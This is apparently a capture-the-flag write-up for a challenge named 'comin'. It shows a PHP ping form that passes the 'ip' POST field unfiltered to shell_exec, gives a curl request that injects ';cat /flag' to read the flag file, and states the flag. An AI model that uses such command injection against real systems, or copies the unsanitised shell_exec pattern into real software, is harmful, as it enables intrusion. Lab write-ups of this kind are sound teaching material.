# Solving comin

The ping form passes the `ip` POST parameter directly to `shell_exec`:

```php
shell_exec("ping -c 3 " . $_POST['ip']);
```

Inject a second command with a semicolon:

```bash
curl -s -X POST http://chall.agrihack.my.id:32004/index.php \
  --data-urlencode 'ip=;cat /flag'
```

The output of `cat /flag` is appended to the ping output.

Flag: `agrihack{c0mm4nd_1nj3ct10n_1s_34sy_d3kkk}`
